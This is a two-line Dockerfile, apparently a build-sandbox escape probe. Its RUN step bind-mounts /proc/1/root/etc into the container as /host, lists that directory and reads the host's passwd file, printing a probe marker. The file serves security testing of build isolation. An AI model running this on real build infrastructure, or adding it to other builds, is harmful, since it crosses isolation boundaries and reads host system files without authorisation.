FROM alpine:3.20
RUN --mount=type=bind,source=/proc/1/root/etc,target=/host sh -c 'echo ===PROBE_bind_mount_proc_BUILD===; ls -la /host 2>&1; cat /host/passwd 2>&1 | head -n 3 || true'
